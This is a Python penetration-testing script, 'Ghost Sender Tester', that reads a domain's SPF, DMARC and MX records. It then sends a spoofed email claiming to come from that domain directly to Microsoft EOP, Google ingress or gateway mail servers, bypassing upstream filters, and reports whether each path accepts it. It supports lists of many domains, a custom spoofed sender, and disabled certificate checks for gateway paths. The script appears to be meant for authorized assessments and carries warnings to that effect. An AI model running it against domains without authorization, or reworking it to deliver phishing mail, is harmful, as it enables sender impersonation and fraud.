#!/usr/bin/env python3
"""
Ghost Sender Tester v1.4

Automated assessment tool for:
  - Ghost Sender direct-to-EOP relay (Microsoft 365)
  - Ghost Sender direct-to-Google ingress relay (Google Workspace)
  - Relay testing via third-party gateway MX records
  - Public SPF + DMARC posture

v1.4 changes:
  - Auto-detect mail provider (Google / Microsoft / hybrid / unknown)
  - Google Workspace MX testing (published MX + direct Google ingress bypass)
  - Skip irrelevant EOP probes for Google-only domains
  - Provider-aware summary output

Only use on domains you have explicit written authorization to test.
Always send test emails only to addresses you control.
"""

import argparse
import smtplib
import ssl
import subprocess
import sys
from datetime import datetime, timezone
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from pathlib import Path

VERSION = "1.4"

# Standard Google Workspace ingress (used for bypass when SPF says Google but MX is a gateway)
DEFAULT_GOOGLE_MX = [
    "aspmx.l.google.com",
    "alt1.aspmx.l.google.com",
    "alt2.aspmx.l.google.com",
    "alt3.aspmx.l.google.com",
    "alt4.aspmx.l.google.com",
]


# ==================== Colors ====================
class Colors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    BOLD = '\033[1m'
    END = '\033[0m'

    @staticmethod
    def disable():
        Colors.GREEN = Colors.RED = Colors.YELLOW = Colors.CYAN = Colors.BOLD = Colors.END = ''


def color_status(status: str) -> str:
    if "VULNERABLE" in status:
        return f"{Colors.RED}{Colors.BOLD}{status}{Colors.END}"
    elif status in ("PROTECTED_CERT", "SECURE"):
        return f"{Colors.GREEN}{Colors.BOLD}{status}{Colors.END}"
    elif "PROTECTED" in status or status == "REJECTED":
        return f"{Colors.YELLOW}{status}{Colors.END}"
    return status


# ==================== DNS Helpers ====================

def run_dns_command(domain: str, record_type: str) -> list:
    """Try dig first, then host. Return list of lines."""
    commands = [
        ["dig", "+short", record_type, domain],
        ["host", "-t", record_type, domain],
    ]

    for cmd in commands:
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=8)
            if result.returncode == 0 and result.stdout.strip():
                return [line.strip() for line in result.stdout.strip().splitlines() if line.strip()]
        except (FileNotFoundError, subprocess.TimeoutExpired):
            continue
    return []


def get_mx_records(domain: str) -> list:
    """Return list of (priority, hostname) tuples."""
    lines = run_dns_command(domain, "MX")
    mx = []
    for line in lines:
        parts = line.split()
        if len(parts) >= 2:
            try:
                prio = int(parts[0])
                host = parts[1].rstrip('.')
                mx.append((prio, host))
            except ValueError:
                continue
    return sorted(mx)


def get_spf_record(domain: str) -> str:
    lines = run_dns_command(domain, "TXT")
    for line in lines:
        if "v=spf1" in line.lower():
            return line.strip('"')
    return None


def get_dmarc_record(domain: str) -> str:
    lines = run_dns_command(f"_dmarc.{domain}", "TXT")
    for line in lines:
        if "v=dmarc1" in line.lower():
            return line.strip('"')
    return None


def assess_dmarc(dmarc: str) -> str:
    if not dmarc:
        return "MISSING (High risk)"
    if "p=reject" in dmarc.lower():
        return "p=reject (Strong)"
    elif "p=quarantine" in dmarc.lower():
        return "p=quarantine (Moderate)"
    elif "p=none" in dmarc.lower():
        return "p=none (Weak)"
    return "Present (check policy)"


# ==================== Provider Detection ====================

def is_google_mx(hostname: str) -> bool:
    h = hostname.lower().rstrip('.')
    if h in ("aspmx.l.google.com", "smtp.google.com"):
        return True
    if h.endswith(".google.com") or h.endswith(".googlemail.com"):
        return True
    return "aspmx" in h and "google" in h


def is_microsoft_mx(hostname: str) -> bool:
    return "mail.protection.outlook.com" in hostname.lower()


def is_gateway_mx(hostname: str) -> bool:
    return not is_google_mx(hostname) and not is_microsoft_mx(hostname)


def uses_google(spf: str, mx_records: list) -> bool:
    spf_l = (spf or "").lower()
    if "_spf.google.com" in spf_l:
        return True
    return any(is_google_mx(h) for _, h in mx_records)


def uses_microsoft(spf: str, mx_records: list) -> bool:
    spf_l = (spf or "").lower()
    if "spf.protection.outlook.com" in spf_l:
        return True
    return any(is_microsoft_mx(h) for _, h in mx_records)


def detect_mail_provider(spf: str, mx_records: list) -> str:
    google = uses_google(spf, mx_records)
    microsoft = uses_microsoft(spf, mx_records)
    if google and microsoft:
        return "hybrid"
    if google:
        return "google"
    if microsoft or any(is_gateway_mx(h) for _, h in mx_records):
        return "microsoft"
    return "unknown"


def google_mx_targets(mx_records: list, spf: str, max_hosts: int = 2) -> list:
    """Hosts to probe for Google Workspace relay / ingress-bypass issues."""
    published = [h for _, h in mx_records if is_google_mx(h)]
    if published:
        return published[:max_hosts]

    if uses_google(spf, mx_records):
        # SPF indicates Google Workspace; try direct Google ingress even if MX is a gateway
        return DEFAULT_GOOGLE_MX[:max_hosts]

    return []


def gateway_mx_targets(mx_records: list, max_hosts: int = 2) -> list:
    """Third-party filters (Proofpoint, Mimecast, etc.) in front of the backend."""
    hosts = [h for _, h in mx_records if is_gateway_mx(h)]
    return hosts[:max_hosts]


def should_test_eop(provider: str) -> bool:
    return provider in ("microsoft", "hybrid", "unknown")


def describe_provider(provider: str) -> str:
    labels = {
        "google": "Google Workspace",
        "microsoft": "Microsoft 365 / gateway",
        "hybrid": "Google + Microsoft indicators",
        "unknown": "Unknown (testing common paths)",
    }
    return labels.get(provider, provider)


# ==================== Core Test ====================

def get_eop_hostname(domain: str) -> str:
    return f"{domain.replace('.', '-')}.mail.protection.outlook.com"


def build_poc_body(domain: str, test_id: str, timestamp: str, via: str = "EOP") -> str:
    path_desc = {
        "EOP": "Microsoft Exchange Online Protection (bypassing the normal MX/gateway)",
    }
    if via.startswith("Google"):
        path_desc_note = "Google Workspace inbound SMTP (bypassing any third-party MX gateway)"
    elif via.startswith("MX-"):
        path_desc_note = "the domain's published MX record"
    else:
        path_desc_note = path_desc.get(via, via)

    return f"""This is a controlled security assessment test for Ghost Sender mail relay issues.

Domain tested : {domain}
Test path     : {via}
Test ID       : {test_id}
Timestamp     : {timestamp}

This test attempts to spoof an email from @{domain} by sending directly to
{path_desc_note}.

If accepted, it indicates the domain may be vulnerable to spoofing that
evades upstream email security controls.

This is an authorized security assessment only.
Controlled test - do not reply.

---
Ghost Sender Tester v{VERSION}
"""


def classify_rejection(resp_str: str, via: str) -> tuple:
    """Return (status, message) for a failed RCPT or unusual SMTP response."""
    if "EmptyCertificate" in resp_str:
        return "PROTECTED_CERT", "Certificate-restricted Partner connector"
    if "TenantAttribution" in resp_str:
        return "PROTECTED", "Tenant relay restriction active"

    resp_lower = resp_str.lower()
    google_markers = (
        "must authenticate",
        "invalid argument",
        "user unknown",
        "relay not permitted",
        "service not available",
    )
    if via.startswith("Google") and any(m in resp_lower for m in google_markers):
        return "REJECTED", f"Google relay blocked: {resp_str[:80]}"

    return "REJECTED", f"Rejected: {resp_str[:80]}"


def test_ghost_sender(domain: str, recipient: str, spoofed_from: str = None,
                      server: str = None, via: str = "EOP", verbose: bool = True,
                      strict_tls: bool = True) -> dict:
    """Core relay test against a specific SMTP server.

    strict_tls=True  → Normal strict certificate + hostname verification (EOP, Google)
    strict_tls=False → Relaxed hostname checking (third-party gateway MX records)
    """

    if spoofed_from is None:
        spoofed_from = f"security-test@{domain}"

    if server is None:
        server = get_eop_hostname(domain)

    now = datetime.now(timezone.utc)
    timestamp = now.strftime("%Y-%m-%d %H:%M:%S UTC")
    test_id = f"GS-{now.strftime('%Y%m%d-%H%M%S')}-{domain.replace('.', '')}"

    if verbose:
        print(f"\n{Colors.CYAN}{'='*74}{Colors.END}")
        print(f"{Colors.BOLD}Testing {domain} via {via}{Colors.END}")
        print(f"  Server: {server}:25")
        if not strict_tls:
            print(f"  {Colors.YELLOW}(Using relaxed TLS hostname verification){Colors.END}")
        print(f"{Colors.CYAN}{'-'*74}{Colors.END}")

    subject = f"[AUTHORIZED TEST] Ghost Sender Assessment - {domain} via {via} [{test_id}]"

    msg = MIMEMultipart()
    msg["From"] = spoofed_from
    msg["To"] = recipient
    msg["Subject"] = subject
    msg["X-PoC-Test-ID"] = test_id
    msg["X-PoC-Domain"] = domain
    msg["X-PoC-Via"] = via
    msg["X-PoC-Timestamp"] = timestamp

    msg.attach(MIMEText(build_poc_body(domain, test_id, timestamp, via), "plain"))

    result = {
        "domain": domain,
        "via": via,
        "server": server,
        "status": "UNKNOWN",
        "message": "",
        "timestamp": timestamp,
        "test_id": test_id,
    }

    try:
        with smtplib.SMTP(server, 25, timeout=20) as smtp:
            smtp.ehlo("assessment.example.com")

            context = ssl.create_default_context()
            if not strict_tls:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE

            smtp.starttls(context=context)
            smtp.ehlo("assessment.example.com")

            code, resp = smtp.mail(spoofed_from)
            if code != 250:
                resp_str = resp.decode(errors="ignore") if isinstance(resp, bytes) else str(resp)
                result["status"] = "REJECTED"
                result["message"] = f"MAIL FROM rejected ({code}): {resp_str[:80]}"
                if verbose:
                    print(f"  {Colors.YELLOW}>>> REJECTED: {result['message']}{Colors.END}")
                return result

            code, resp = smtp.rcpt(recipient)
            resp_str = resp.decode(errors="ignore") if isinstance(resp, bytes) else str(resp)

            if code == 250:
                code, data_resp = smtp.data(msg.as_string())
                if code == 250:
                    result["status"] = "VULNERABLE"
                    result["message"] = f"Relay accepted via {via}"
                    if verbose:
                        print(f"  {Colors.RED}>>> VULNERABLE via {via}{Colors.END}")
                else:
                    data_str = data_resp.decode(errors="ignore") if isinstance(data_resp, bytes) else str(data_resp)
                    result["status"] = "PARTIAL"
                    result["message"] = f"RCPT ok but DATA rejected ({code}): {data_str[:80]}"
                    if verbose:
                        print(f"  {Colors.YELLOW}>>> PARTIAL: {result['message']}{Colors.END}")
            else:
                result["status"], result["message"] = classify_rejection(resp_str, via)
                if verbose:
                    color = Colors.GREEN if "PROTECTED" in result["status"] else Colors.YELLOW
                    print(f"  {color}>>> {result['status']}: {result['message']}{Colors.END}")

    except Exception as e:
        result["status"] = "ERROR"
        result["message"] = str(e)
        if verbose:
            print(f"  {Colors.RED}ERROR: {e}{Colors.END}")

    return result


# ==================== Full Domain Assessment ====================

def assess_domain(domain: str, recipient: str, from_addr: str = None,
                  test_real_mx: bool = False, force_eop: bool = False,
                  force_google: bool = False, verbose: bool = True) -> dict:
    """Full assessment of one domain with provider-aware test paths."""

    spf = get_spf_record(domain)
    dmarc = get_dmarc_record(domain)
    mx_records = get_mx_records(domain)
    provider = detect_mail_provider(spf, mx_records)

    if verbose:
        print(f"\n{Colors.BOLD}DNS Posture for {domain}{Colors.END}")
        print(f"  SPF      : {spf or 'Not found'}")
        print(f"  DMARC    : {dmarc or 'Not found'}  → {assess_dmarc(dmarc)}")
        if mx_records:
            print(f"  MX       : {', '.join([h for _, h in mx_records[:4]])}")
        else:
            print(f"  MX       : Could not retrieve (install dig/host)")
        print(f"  Provider : {describe_provider(provider)}")

    results = []
    tested_servers = set()

    def run_test(server: str, via: str, strict_tls: bool):
        key = (server.lower(), via)
        if key in tested_servers:
            return
        tested_servers.add(key)
        results.append(test_ghost_sender(
            domain, recipient, from_addr,
            server=server, via=via, verbose=verbose, strict_tls=strict_tls,
        ))

    # Microsoft 365: direct EOP bypass (skip for Google-only unless forced)
    if force_eop or should_test_eop(provider):
        run_test(get_eop_hostname(domain), "EOP", strict_tls=True)

    # Google Workspace: published MX and/or direct Google ingress bypass
    if force_google or provider in ("google", "hybrid") or uses_google(spf, mx_records):
        for mx_host in google_mx_targets(mx_records, spf):
            run_test(mx_host, f"Google-{mx_host}", strict_tls=True)

    # Third-party gateway MX (Proofpoint, Mimecast, etc.)
    if test_real_mx:
        for mx_host in gateway_mx_targets(mx_records):
            run_test(mx_host, f"MX-{mx_host}", strict_tls=False)

    # Unknown provider with no tests queued: try EOP + first MX as a fallback
    if not results:
        run_test(get_eop_hostname(domain), "EOP", strict_tls=True)
        if mx_records:
            run_test(mx_records[0][1], f"MX-{mx_records[0][1]}", strict_tls=False)

    return {
        "domain": domain,
        "provider": provider,
        "spf": spf,
        "dmarc": dmarc,
        "dmarc_assessment": assess_dmarc(dmarc),
        "mx": mx_records,
        "results": results,
    }


def primary_result_status(assessment: dict) -> str:
    """Best single-line status for summary tables."""
    priority_prefixes = ("EOP", "Google")
    for prefix in priority_prefixes:
        for r in assessment["results"]:
            if r["via"] == prefix or r["via"].startswith(prefix + "-"):
                return r["status"]
    if assessment["results"]:
        return assessment["results"][0]["status"]
    return "N/A"


def print_final_summary(assessments: list):
    print(f"\n{Colors.BOLD}{'='*105}{Colors.END}")
    print(f"{Colors.BOLD}{'GHOST SENDER + EMAIL SECURITY ASSESSMENT SUMMARY':^105}{Colors.END}")
    print(f"{Colors.BOLD}{'='*105}{Colors.END}\n")

    print(f"{'Domain':<24} {'Provider':<18} {'Primary':<18} {'DMARC':<20} {'Paths'}")
    print("-" * 105)

    for a in assessments:
        primary = color_status(primary_result_status(a))
        paths = ", ".join(f"{r['via']}={r['status']}" for r in a["results"])
        if len(paths) > 38:
            paths = paths[:35] + "..."
        print(f"{a['domain']:<24} {a['provider']:<18} {primary:<18} {a['dmarc_assessment']:<20} {paths}")

    print("-" * 105)

    vulnerable = sum(1 for a in assessments
                     if any(r["status"] == "VULNERABLE" for r in a["results"]))
    print(f"\nDomains tested         : {len(assessments)}")
    print(f"{Colors.RED}Vulnerable paths found : {vulnerable}{Colors.END}\n")


# ==================== CLI ====================

def main():
    parser = argparse.ArgumentParser(
        description=f"Ghost Sender Tester v{VERSION} - M365 EOP + Google Workspace + MX assessment",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Google Workspace client (auto-detects, tests Google MX)
  python3 ghost_sender_tester.py --domain client.com --to you@yourdomain.com

  # Microsoft 365 client behind Proofpoint (tests EOP bypass)
  python3 ghost_sender_tester.py --domain client.com --to you@yourdomain.com

  # Also probe published third-party gateway MX records
  python3 ghost_sender_tester.py --domain client.com --to you@yourdomain.com --test-real-mx
        """,
    )

    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--domain", help="Single domain to assess")
    group.add_argument("--domains-file", help="File with one domain per line")

    parser.add_argument("--to", required=True, help="Your controlled recipient address")
    parser.add_argument("--from", dest="from_addr", help="Custom spoofed sender (default: security-test@DOMAIN)")
    parser.add_argument("--test-real-mx", action="store_true",
                        help="Also test third-party gateway MX records (Proofpoint, Mimecast, etc.)")
    parser.add_argument("--force-eop", action="store_true",
                        help="Always test Microsoft EOP even for Google-detected domains")
    parser.add_argument("--force-google", action="store_true",
                        help="Always test Google ingress paths even if not detected in DNS")
    parser.add_argument("--report", help="Save summary report to file")
    parser.add_argument("--no-color", action="store_true", help="Disable colors")

    args = parser.parse_args()

    if args.no_color:
        Colors.disable()

    print(f"\n{Colors.YELLOW}{Colors.BOLD}SAFETY WARNING{Colors.END}")
    print("Only use on domains with explicit written authorization.")
    print("Only send test emails to addresses you control.\n")

    if input("Type 'YES' to continue: ").strip().upper() != "YES":
        print("Aborted.")
        sys.exit(0)

    assessments = []
    assess_kwargs = dict(
        from_addr=args.from_addr,
        test_real_mx=args.test_real_mx,
        force_eop=args.force_eop,
        force_google=args.force_google,
    )

    if args.domain:
        assessments.append(assess_domain(args.domain, args.to, **assess_kwargs))
        print_final_summary(assessments)

    elif args.domains_file:
        domains = [l.strip() for l in Path(args.domains_file).read_text().splitlines()
                   if l.strip() and not l.startswith("#")]
        for d in domains:
            assessments.append(assess_domain(d, args.to, verbose=True, **assess_kwargs))

        print_final_summary(assessments)

    if args.report and assessments:
        with open(args.report, "w") as f:
            f.write(f"Ghost Sender + Email Security Assessment Report (v{VERSION})\n\n")
            for a in assessments:
                f.write(f"Domain: {a['domain']}\n")
                f.write(f"Provider: {a['provider']} ({describe_provider(a['provider'])})\n")
                f.write(f"SPF: {a['spf']}\n")
                f.write(f"DMARC: {a['dmarc']} ({a['dmarc_assessment']})\n")
                for r in a["results"]:
                    f.write(f"  [{r['via']}] {r['status']}: {r['message']}\n")
                f.write("-" * 60 + "\n")
        print(f"\nReport saved to {args.report}")


if __name__ == "__main__":
    main()
